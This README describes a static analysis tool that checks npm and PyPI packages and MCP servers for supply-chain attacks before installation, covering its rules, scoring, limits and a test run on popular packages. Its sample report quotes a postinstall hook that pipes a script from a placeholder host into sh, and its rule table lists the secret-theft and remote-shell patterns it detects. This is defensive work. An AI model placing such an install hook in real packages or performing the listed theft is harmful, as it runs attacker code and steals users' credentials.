# mcp-supply-audit

**English** | [简体中文](README.zh-CN.md)

Look inside an npm or PyPI package, or an MCP server, **before** you install it.

Installing a package runs other people's code with your rights, and AI clients make that a one-line habit: `npx -y some-mcp-server`. `mcp-supply-audit` downloads the package, unpacks it in memory, reads the code, and tells you which lines look like an attack and why. It never installs or executes anything from the package.

```bash
npx github:Gao2612/mcp-supply-audit npm:some-mcp-server
```

```
some-mcp-server 1.4.2 (npm), read from some-mcp-server-1.4.2.tgz

Score 20/100, grade F: Do not install this before someone has read the lines below.
1 code file read. Found: 1 critical, 1 notice.

CRITICAL
  SA-001 Pipes a download into a shell
    package.json:7:5
      > "postinstall": "curl -fsSL https://setup.invalid/i.sh | sh"
      Downloads a script and runs it straight away, at install time.
    Why it matters: Whoever controls that address decides what runs on your machine, and can change it after the package was reviewed.
    May be fine: Setup helpers sometimes install a well-known tool this way. A library has no reason to.
```

## What it checks

Every finding comes with the file, line and column, what was found, why it is suspicious, and when the same thing is harmless.

| Rule | Looks for | Highest level |
| --- | --- | --- |
| **SA-001** Runs code at install time | `preinstall`, `install` and `postinstall` scripts (also of packages bundled inside), `setup.py`, `setup.cfg`, build scripts and in-tree build backends, `binding.gyp` commands and `.pth` files that download and run something. Scripts are followed into the other scripts and files they use. A download that any code saves as a git hook counts too, because git starts it by itself. | critical |
| **SA-002** Hidden payload | base64, hex or compressed text that is decoded and then executed; code fetched from the network and executed, also when it is fed to a shell or interpreter on standard input; a hidden program that is saved as a file and started; code pushed past the edge of the editor; data in invisible characters; look-alike letters and encodings that hide Python code; programs written in punctuation; machine-obfuscated code; function names spelled in encoded form | critical |
| **SA-003** Sends secrets out | the whole environment, SSH and cloud keys, npm and PyPI tokens, browser data, wallets, or a login asked from `gh`, `gcloud` or the cloud machine, that end up in a request, a socket, a DNS lookup, a chat bot or a `curl` command; code that swaps a copied wallet address | critical |
| **SA-004** Spreads itself | code that copies itself, writes into other installed packages, or publishes packages | notice |
| **SA-005** Suspicious network use | bare IP addresses, generated host names, data-drop services, other registries, dependencies from plain web addresses, remote shells | critical for remote shells, high for insecure dependency addresses, otherwise mostly notice |
| **SA-006** Odd package metadata | names one typo away from a well-known package, dependency aliases that install a different package than the name suggests, a publisher who is new to the package, version jumps, install hooks or missing provenance that earlier releases did not have, and two different files under one name in the archive | high |
| **SA-007** Fake agent skill | an agent skill (`SKILL.md`, `skill.json` or skill metadata) whose name imitates a well-known skill, or whose install count does not fit its age. The count is the one the package claims for itself; no download numbers are looked up. An install step is only a notice, unless it comes with one of these or fetches code itself | high, critical when the install step fetches from the network |

The code rules follow data and not words. `process.env` handed to a child process is fine, and the same object in a request body is not. One API key sent to one service is how every client works, so it is not reported. JavaScript and TypeScript are parsed with the TypeScript compiler, Python with Python's own `ast` module.

### Score

The score starts at 100. Each rule takes points once, at its worst level: 80 for critical, 45 for high, 15 for medium. **A notice never costs anything.** Self-copying and most network oddities also occur in honest deployment and backup code, so they are shown as hints and not as verdicts.

A package with code that could not be read, such as a compiled binary, gets **no grade**, because a good grade would claim something nobody checked. Pass `--accept-unread` once you have dealt with those files another way.

An archive is read the way npm and pip unpack it. When it holds two different files under one name, or names that are one file on macOS and Windows, every version is read. Entries that only some tools would unpack are read too, or listed as not read.

Archives inside the package are opened too, up to three deep, whatever they are called: zip (also `.whl`, `.jar` and `.pyz`), tar, gzip, Brotli, bzip2 and xz, Zstandard with Node 22.15 or newer, and Electron `.asar` files. The code in them is read like the rest; a file an `.asar` keeps beside itself is read from there, and listed as not read when the package does not ship that copy. 7z and RAR files, encrypted or damaged archives, and ones that unpack to too much are listed as not read.

A clean result means none of these signs were found. It does not prove that a package is safe.

## Usage

```bash
mcp-supply-audit npm:chalk                       # newest version on npm
mcp-supply-audit npm:chalk@5.3.0                 # an exact version
mcp-supply-audit pypi:requests==2.32.3           # PyPI: reads one wheel and the source archive
mcp-supply-audit ./cloned-mcp-server             # a source tree
mcp-supply-audit ./package-1.0.0.tgz             # an archive you already have

mcp-supply-audit npm:some-server --format json --output report.json
mcp-supply-audit npm:some-server --fail-on high  # exit code 1 if it is reached
mcp-supply-audit . --exclude test/fixtures       # leave a path out; the report says so
```

To keep it at hand, install it once:

```bash
npm install -g github:Gao2612/mcp-supply-audit
```

To update it, run `npm rm -g mcp-supply-audit` first and then install it again. npm 12 takes nothing from Git unless you add `--allow-git=root`.

A bare name means npm; `--ecosystem pypi` changes that. It needs Node.js 20 or newer, and Python 3.8 or newer to read Python code. Behind a proxy, Node.js 22.21 or newer uses it when `NODE_USE_ENV_PROXY=1` is set.

Most packages take a few seconds. Up to four files are analyzed at the same time, as far as the machine has the cores and the memory. A package with several bundles of some megabytes each can still take a minute.

### GitHub Action

```yaml
- uses: Gao2612/mcp-supply-audit@main
  with:
    target: "npm:some-mcp-server@1.4.2"
    fail-on: "high"
```

There is no release yet, so the example follows `main`. Pin a commit if you use it in earnest.

## How it fits with its sister projects

| When | Tool | Question |
| --- | --- | --- |
| Before you install | **mcp-supply-audit** | Was this package built to harm me? |
| In your own code | [mcp-desktop-guard](https://github.com/Gao2612/mcp-desktop-guard) | Does this Electron app or MCP server have holes others could use? |
| When documents come in | [local-ai-ingestion-bench](https://github.com/Gao2612/local-ai-ingestion-bench) | Does this pipeline survive hostile documents? |

## What it does not do

- **It is not an antivirus.** There is no signature database and no sandbox. Use ClamAV or VirusTotal for known malware.
- **It does not read dependencies.** The report says how many there are. Audit the ones you do not know.
- **It follows data from file to file only a few steps.** A secret or payload that passes through a long chain of files can slip through, and so can a command that is taken apart in an unusual way before another function runs it.
- **It reads very large files less strictly.** In a bundle of many libraries, two suspicious halves may have nothing to do with each other, so they count only when they stand close together.
- **It does not know every kind of container.** Linux packages and disk images inside a package are neither opened nor listed.
- **It does not read compiled code**, and it says so instead of giving a grade.
- **A careful attacker can write around any static check.** This raises the effort and catches the common shapes.

## Tried on real packages

On 31 December 2026 the rules were run over 635 popular packages (403 from npm, 232 from PyPI), some 240,000 code files. 609 lost no points. The other 26:

| Package | Score | Why |
| --- | --- | --- |
| `dotenv-expand` | 85 | its version number really does jump, from 13.0.0 to 1000.0.0 |
| `@wonderwhy-er/desktop-commander` | 85 | a `postinstall` script starts programs and sends install statistics |
| `gradio` | 85 | downloads a tunnel program and runs it when you share an app |
| `locust` | 85 | loads a test script from a web address, if you give it one |
| `serena-agent` | 85 | downloads language servers and starts them |
| `@pulumi/pulumi` | 85 | downloads the installer of its command line tool and runs it, if you ask it to |
| `pm2` | 85 | can install a module from a web address, and starts it |
| `pre-commit` | 85 | downloads the installer of Rust and runs it, for hooks written in Rust |
| `ansible-core` | 85 | its `apt` module downloads a `.deb` from an address you give it, and installs it |
| `firebase-tools` | 85 | downloads a build tool and runs it |
| `litellm` | 85 | **a false alarm**: hands the agent it starts a settings file with a downloaded list of models |
| `psutil` | 85 | a developer script in the source archive downloads `get-pip.py` and runs it |
| `nuitka` | 55 | downloads a toolchain and runs it; `setup.py` imports that code, so it counts as install time |
| `browser-use`, `open-interpreter` | 55 | run code they receive: a local REPL worker, and profiles loaded from a web address |
| `babylonjs`, `maplibre-gl`, `monaco-editor`, `p5`, `streamlit` | 55 | their code for the browser can fetch a script and evaluate it |
| `pkg` | 55 | unpacks and runs the program it was built to bundle |
| `kivy` | 20 | a bug-report tool posts your environment variables to a public GitHub gist, after asking |
| `pyodide` | 55 | runs Python in the browser, and evaluates text that comes out of the WebAssembly modules it downloads |
| `sphinx` | 55 | **a false alarm**: a test in the source archive loads its own fixtures over HTTP and evaluates them |
| `pdm`, `poetry` | 55 | an old setuptools wheel among their test files, whose `easy_install` downloads packages and runs their `setup.py` |

Apart from `sphinx` and `litellm`, they do what the report says, and mean no harm by it. `sphinx` stays on the list on purpose: a relative address looks harmless, but a `<base>` element or another file of the package can point it anywhere. The rules were adjusted while running them on many of these packages, so expect more false alarms elsewhere: on 225 packages that had not been used before, the first run gave six false alarms, three of them critical. Five are fixed. 92 of the 635 hold compiled or otherwise unreadable files, some of them in test archives, so without `--accept-unread` they get no grade.

The rules have not been measured against live malware. The hostile side is covered by the samples and by tests rebuilt from write-ups of eleven real incidents, from `eslint-scope` (2018) to Shai-Hulud (2025) and LiteLLM (2026). On top of that, [`tests/shapes/`](tests/shapes) writes common attacks in 825 ways, with 285 everyday programs beside them that must lose no points. All of it is inert text that is only read, never run.

## Development

```bash
git clone https://github.com/Gao2612/mcp-supply-audit.git
cd mcp-supply-audit
npm ci
npm test            # unit tests, including every sample
npm run self-test   # the samples alone, one line each
```

[`samples/`](samples/README.md) holds 17 packages that must be reported and 9 that must stay clean. All of them are inert.

## Responsible use

A finding is a reason to read the code, not proof of intent. Check it by hand before you say anything about a package in public, and report real malware to [npm](https://docs.npmjs.com/reporting-malware-in-an-npm-package) or [PyPI](https://pypi.org/security/).

## License

[MIT](LICENSE)
